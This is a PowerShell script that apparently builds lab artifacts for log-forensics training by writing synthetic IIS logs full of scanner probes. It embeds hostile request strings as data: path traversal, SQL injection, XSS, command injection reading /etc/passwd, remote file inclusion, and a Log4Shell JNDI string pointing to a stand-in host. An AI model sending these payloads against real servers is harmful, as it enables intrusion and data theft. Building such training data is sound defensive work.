# Writes a week of older IIS logs, full of normal traffic and scanner noise.
# Windows PowerShell 5.1. Called by tests/Build-LabArtifacts.ps1, or by hand:
#   .\Build-OldIisLogs.ps1 -OldLogs @{ Days = 7; From = '2026-11-14'; BenignPerDay = 200; MaxAttackLinesPerDay = 300; RotatedDay = '2026-11-13' } -OutFolder D:\lab\C\inetpub\logs\LogFiles\W3SVC1
# Nothing here is a working attack: the probes are only text in a log line.
param([Parameter(Mandatory)][hashtable]$OldLogs, [Parameter(Mandatory)][string]$OutFolder)
$ErrorActionPreference = 'Stop'
. (Join-Path $PSScriptRoot 'Lib\NemesIIS-Helpers.ps1')

$server = '10.0.0.5'
$benign = @(
    @{ Method = 'GET'; Path = '/'; Status = 200 }
    @{ Method = 'GET'; Path = '/Default.aspx'; Status = 200 }
    @{ Method = 'GET'; Path = '/favicon.ico'; Status = 200 }
    @{ Method = 'GET'; Path = '/css/site.css'; Status = 304 }
    @{ Method = 'GET'; Path = '/js/site.js'; Status = 304 }
    @{ Method = 'GET'; Path = '/images/logo.png'; Status = 200 }
    @{ Method = 'GET'; Path = '/missing.aspx'; Status = 404 }
)
$probes = @(
    @{ Method = 'GET'; Path = '/../../windows/win.ini'; Status = 404; UA = 'Nikto' }
    @{ Method = 'GET'; Path = '/%2e%2e%2fwindows/win.ini'; Status = 404; UA = 'Nikto' }
    @{ Method = 'GET'; Path = '/..%5c..%5cboot.ini'; Status = 404; UA = 'Nikto' }
    @{ Method = 'GET'; Path = '/?id=1%27+OR+1%3D1--'; Status = 500; UA = 'sqlmap/1.5' }
    @{ Method = 'GET'; Path = '/?id=1+UNION+SELECT+null,null--'; Status = 500; UA = 'sqlmap/1.5' }
    @{ Method = 'GET'; Path = '/?id=1%27%3BWAITFOR+DELAY+%270%3A0%3A5%27--'; Status = 500; UA = 'sqlmap/1.5' }
    @{ Method = 'GET'; Path = '/?q=%3Cscript%3Ealert(1)%3C/script%3E'; Status = 200; UA = 'Mozilla/5.0' }
    @{ Method = 'GET'; Path = '/?file=php://filter/resource=index.php'; Status = 404; UA = 'Nikto' }
    @{ Method = 'GET'; Path = '/?page=http://198.51.100.99/shell.txt'; Status = 404; UA = 'Nikto' }
    @{ Method = 'GET'; Path = '/?cmd=%3Bcat%20/etc/passwd'; Status = 500; UA = 'Nikto' }
    @{ Method = 'GET'; Path = '/?cmd=%7Cwhoami'; Status = 500; UA = 'Nikto' }
    @{ Method = 'PUT'; Path = '/cmd.aspx'; Status = 400; UA = 'Nikto' }
    @{ Method = 'GET'; Path = '/shell.php'; Status = 404; UA = 'Nikto' }
    @{ Method = 'GET'; Path = '/1.asp'; Status = 404; UA = 'Nikto' }
    @{ Method = 'GET'; Path = '/up.aspx'; Status = 404; UA = 'Nikto' }
    @{ Method = 'GET'; Path = '/'; Status = 404; UA = '${jndi:ldap://198.51.100.99/x}' }
    @{ Method = 'POST'; Path = '/?class.module.classLoader=1'; Status = 500; UA = 'Mozilla/5.0' }
    @{ Method = 'GET'; Path = '/wp-admin/'; Status = 404; UA = 'Nikto' }
    @{ Method = 'GET'; Path = '/.git/config'; Status = 404; UA = 'Nikto' }
)
$extraField = 'X-Forwarded-For'

function New-Day([datetime]$day, [bool]$rotated) {
    $file = Join-Path $OutFolder ('u_ex{0}.log' -f $day.ToString('yyMMdd'))
    if (Test-Path -LiteralPath $file) { return $false }      # never overwrites the attack day
    $rnd = New-Object Random ([int]$day.ToString('yyyyMMdd'))
    $rows = New-Object System.Collections.ArrayList
    for ($i = 0; $i -lt $OldLogs.BenignPerDay; $i++) {
        $b = $benign[$rnd.Next(0, $benign.Count)]; $ip = @('192.0.2.10', '192.0.2.11')[$rnd.Next(0, 2)]
        [void]$rows.Add([PSCustomObject]@{ Time = $day.AddSeconds($rnd.Next(0, 86400)); Method = $b.Method; Path = $b.Path; Status = $b.Status; IP = $ip; UA = 'Mozilla/5.0' })
    }
    $count = $rnd.Next(5, $OldLogs.MaxAttackLinesPerDay + 1)
    for ($i = 0; $i -lt $count; $i++) {
        $p = $probes[$rnd.Next(0, $probes.Count)]
        [void]$rows.Add([PSCustomObject]@{ Time = $day.AddSeconds($rnd.Next(0, 86400)); Method = $p.Method; Path = $p.Path; Status = $p.Status; IP = '198.51.100.50'; UA = $p.UA })
    }
    $sorted = @($rows | Sort-Object Time)
    $lines = New-Object System.Collections.ArrayList
    [void]$lines.Add('#Software: Microsoft Internet Information Services 10.0')
    [void]$lines.Add('#Version: 1.0')
    [void]$lines.Add("#Date: $($day.ToString('yyyy-MM-dd')) 00:00:00")
    [void]$lines.Add($hdr)
    $half = [int]($sorted.Count / 2); $changed = $false
    for ($i = 0; $i -lt $sorted.Count; $i++) {
        $x = $sorted[$i]
        if ($rotated -and -not $changed -and $i -ge $half) { [void]$lines.Add("$hdr $extraField"); $changed = $true }
        $line = "$($x.Time.ToString('yyyy-MM-dd HH:mm:ss')) $server $($x.Method) $($x.Path) - 80 - $($x.IP) $($x.UA) - $($x.Status) 0 0 12"
        if ($rotated -and $changed) { $line += ' 192.0.2.99' }
        [void]$lines.Add($line)
    }
    [IO.File]::WriteAllLines($file, [string[]]$lines)
    return $true
}

[void][IO.Directory]::CreateDirectory($OutFolder)
$written = 0
$rotatedDay = [datetime]::ParseExact($OldLogs.RotatedDay, 'yyyy-MM-dd', [Globalization.CultureInfo]::InvariantCulture)
if (New-Day $rotatedDay $true) { $written++ }
$from = [datetime]::ParseExact($OldLogs.From, 'yyyy-MM-dd', [Globalization.CultureInfo]::InvariantCulture)
for ($i = 0; $i -lt $OldLogs.Days; $i++) { if (New-Day $from.AddDays($i) $false) { $written++ } }
"Old IIS logs  : $written file(s) in $OutFolder"
